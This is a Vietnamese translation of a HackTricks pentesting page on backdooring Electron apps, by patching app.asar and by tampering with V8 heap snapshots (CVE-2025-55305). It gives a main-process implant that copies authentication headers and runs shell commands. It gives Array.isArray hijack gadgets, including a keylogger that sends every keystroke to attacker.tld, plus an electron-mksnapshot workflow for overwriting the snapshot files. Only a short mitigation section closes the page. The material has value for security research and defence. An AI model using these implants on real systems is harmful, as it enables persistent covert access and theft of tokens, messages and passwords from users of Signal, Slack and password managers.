# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Chèn mã cục bộ vào Electron và giả mạo snapshot

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Chèn mã cục bộ vào Electron

Nếu có thể sửa đổi hoặc chèn công cụ theo dõi vào một ứng dụng Electron được cài đặt cục bộ, bạn có thể khiến ứng dụng thực thi JavaScript tùy ý. Xem:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Để tìm hiểu về bề mặt gỡ lỗi Node inspector hoặc Chromium DevTools cục bộ, xem [Lạm dụng gỡ lỗi Node inspector/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Cài cấy sau khai thác: cấy ghép ASAR/tiến trình chính

Nếu có được **quyền ghi** vào thư mục tài nguyên của ứng dụng Electron, một cách thức hậu khai thác rất thiết thực là **vá `app.asar`** (hoặc điểm vào JS mà ứng dụng tải) rồi chờ người dùng khởi chạy lại ứng dụng. Khác với XSS chỉ xảy ra ở renderer, mã được tải từ **tiến trình chính** chạy trong **môi trường chạy Node.js** của ứng dụng, nên thường có thể truy cập **hệ thống tệp**, khởi chạy lệnh, móc vào các API của Electron, và kiểm tra trạng thái ứng dụng đã xác thực.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Quy trình điển hình:

1. Giải nén `app.asar` và xác định tệp khởi động thực sự từ `package.json` (`main`) hoặc logic khởi chạy hiện có.
2. Thêm một trình tải nhỏ vào **tiến trình chính** (hoặc móc vào preload/tiến trình chính) rồi đóng gói lại kho lưu trữ.
3. Chờ ứng dụng khởi động lại và dùng mã cấy ghép để thu thập dữ liệu lúc chạy sau khi người dùng mở khóa hoặc xác thực vào ứng dụng máy tính để bàn.

Ví dụ bản vá khởi động tối giản:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Ý nghĩa thực tiễn:

- **Đánh cắp dữ liệu từ ứng dụng khách đáng tin cậy**: sau khi ứng dụng máy tính để bàn giải mã hoặc tải dữ liệu cho người dùng, mã cấy ghép có thể đọc dữ liệu đó từ môi trường lúc chạy. Vì vậy, **ứng dụng nhắn tin E2EE** (Signal/Slack/Mattermost) và **trình quản lý kho bí mật/mật khẩu** vẫn là mục tiêu hấp dẫn ở lớp điểm cuối.
- **Lạm dụng phiên/token**: mã cấy ghép Electron có thể đánh cắp cookie ứng dụng, bearer token, tiêu đề yêu cầu, tệp không gian làm việc hoặc thông tin xác thực kho mã nguồn mà ứng dụng đang chạy có thể truy cập (ví dụ: tiện ích mở rộng VS Code đã xác thực hoặc tích hợp Git).
- **Chuyển hướng qua ngữ cảnh nạn nhân**: ứng dụng đã bị vá có thể chuyển tiếp yêu cầu qua máy trạm của nạn nhân, tái sử dụng IP, dấu vân tay TLS và phiên ứng dụng của nạn nhân thay vì chỉ trích xuất token thô.

> [!NOTE]
> Nếu mục tiêu bật **tính toàn vẹn ASAR** / **OnlyLoadAppFromAsar** hoặc **cầu chì** Electron được tăng cường bảo mật, có thể bạn sẽ cần một phương thức tải mã cục bộ khác (ví dụ: lạm dụng cầu chì hoặc giả mạo snapshot). Xem trang chèn mã dành riêng cho macOS để biết thêm các tùy chọn cấy ghép cục bộ và chi tiết về cầu chì.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Cài cửa hậu cục bộ bằng cách giả mạo snapshot heap V8 (Electron/Chromium) – CVE-2025-55305

Các ứng dụng dựa trên Electron và Chromium giải tuần tự hóa snapshot heap V8 dựng sẵn khi khởi động (`v8_context_snapshot.bin`, và tùy chọn `browser_v8_context_snapshot.bin`) để khởi tạo từng V8 isolate (main, preload, renderer). Trước đây, các cơ chế bảo vệ tính toàn vẹn của Electron không xem những snapshot này là nội dung thực thi, nên chúng lọt qua cả cơ chế thực thi tính toàn vẹn dựa trên cầu chì lẫn các bước kiểm tra chữ ký mã của hệ điều hành. Do đó, thay thế snapshot trong một bản cài đặt có thể ghi được bởi người dùng sẽ cung cấp khả năng thực thi mã bí mật, dai dẳng bên trong ứng dụng mà không cần sửa đổi các tệp nhị phân đã ký hoặc ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Các điểm chính

- Khoảng trống về tính toàn vẹn: `EnableEmbeddedAsarIntegrityValidation` và `OnlyLoadAppFromAsar` xác thực JavaScript của ứng dụng bên trong ASAR, nhưng không bao gồm snapshot heap V8 (CVE-2025-55305). Chromium cũng không kiểm tra tính toàn vẹn của snapshot.<sup>[[3]](#references)[[4]](#references)</sup>
- Điều kiện tiên quyết để tấn công: Ghi tệp cục bộ vào thư mục cài đặt ứng dụng. Điều này thường gặp trên các hệ thống cài ứng dụng Electron hoặc trình duyệt Chromium trong các đường dẫn mà người dùng có quyền ghi (ví dụ: %AppData%\Local trên Windows; /Applications trong một số điều kiện nhất định trên macOS).
- Tác động: Thực thi JavaScript đáng tin cậy của kẻ tấn công trong mọi isolate bằng cách ghi đè một hàm dựng sẵn thường dùng (một “gadget”), cho phép duy trì quyền truy cập và né tránh xác minh chữ ký mã.
- Phạm vi bị ảnh hưởng: Ứng dụng Electron (kể cả khi đã bật fuse) và các trình duyệt dựa trên Chromium tải snapshot từ những vị trí mà người dùng có quyền ghi.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Tạo snapshot độc hại mà không cần xây dựng Chromium

- Dùng gói dựng sẵn `electron-mksnapshot` để biên dịch mã tải JS thành snapshot rồi ghi đè `v8_context_snapshot.bin` của ứng dụng.<sup>[[5]](#references)[[6]](#references)</sup>

Payload tối giản gây lỗi khi gọi `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Định tuyến payload nhận biết isolate (chạy mã khác nhau trong tiến trình chính và trình kết xuất)

- Phát hiện tiến trình chính: Các biến toàn cục chỉ có trong Node như `process.pid`, `process.binding()` hoặc `process.dlopen` hiện diện trong isolate của tiến trình chính.
- Phát hiện trình duyệt/trình kết xuất: Các biến toàn cục chỉ có trong trình duyệt như `alert` khả dụng khi chạy trong ngữ cảnh tài liệu.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Ví dụ về gadget thăm dò các khả năng Node của tiến trình chính một lần

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>PoC đánh cắp dữ liệu trong ngữ cảnh trình kết xuất/trình duyệt (ví dụ: Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Quy trình thao tác

1) Viết `payload.js` để ghi đè một hàm dựng sẵn phổ biến (ví dụ: `Array.isArray`) và tùy chọn phân nhánh theo từng isolate.
2) Dựng snapshot mà không cần mã nguồn Chromium bằng phiên bản chính của `electron-mksnapshot` khớp với phiên bản chính của Electron mục tiêu:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Ghi đè (các) tệp snapshot của ứng dụng mục tiêu theo cài đặt fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (được các tiến trình không phải tiến trình chính sử dụng, và được tiến trình chính sử dụng trừ khi fuse snapshot riêng cho trình duyệt được bật)
   - `browser_v8_context_snapshot.bin` (được tiến trình chính sử dụng khi bật `LoadBrowserProcessSpecificV8Snapshot`)
4) Khởi chạy ứng dụng; gadget sẽ thực thi mỗi khi hàm dựng sẵn đã chọn được sử dụng.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Ghi chú và các điểm cần cân nhắc

- Vượt qua kiểm tra tính toàn vẹn/chữ ký: Các tệp snapshot không được xem là tệp thực thi gốc trong quá trình kiểm tra chữ ký mã và (trong lịch sử) không nằm trong phạm vi các fuse của Electron hoặc cơ chế kiểm soát tính toàn vẹn của Chromium.
- Duy trì quyền truy cập: Thay thế snapshot trong thư mục cài đặt mà người dùng có quyền ghi thường vẫn tồn tại sau khi khởi động lại ứng dụng và trông giống như một ứng dụng hợp pháp đã ký.
- Trình duyệt Chromium: Cách can thiệp tương tự cũng áp dụng cho Chrome/các trình duyệt phái sinh được cài đặt ở những vị trí mà người dùng có quyền ghi. Chrome có các biện pháp giảm thiểu tính toàn vẹn khác, nhưng tuyên bố rõ rằng các cuộc tấn công cần hiện diện trực tiếp tại máy bị loại khỏi mô hình đe dọa của hãng.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Phát hiện và giảm thiểu

- Coi snapshot là nội dung thực thi và đưa chúng vào cơ chế thực thi tính toàn vẹn (bản sửa lỗi CVE-2025-55305).
- Ưu tiên các vị trí cài đặt chỉ quản trị viên mới có quyền ghi; thiết lập giá trị chuẩn và theo dõi hàm băm của `v8_context_snapshot.bin` và `browser_v8_context_snapshot.bin`.
- Phát hiện sớm việc ghi đè các hàm dựng sẵn trong giai đoạn khởi chạy và những thay đổi snapshot bất thường; cảnh báo khi snapshot được giải tuần tự không khớp với các giá trị dự kiến.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [JS-Tap v3: Khai thác hậu xâm nhập điểm cuối bằng implant JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Vô hiệu hóa các bước kiểm tra tính toàn vẹn mã để cài cửa hậu cục bộ vào Signal, 1Password, Slack và nhiều ứng dụng khác](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Cầu chì Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Tính toàn vẹn ASAR của Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Snapshot khởi động tùy chỉnh của V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: Vô hiệu hóa tải mã chưa được ký (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Câu hỏi thường gặp về bảo mật Chrome: các cuộc tấn công cần có quyền truy cập trực tiếp vào thiết bị nằm ngoài phạm vi](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
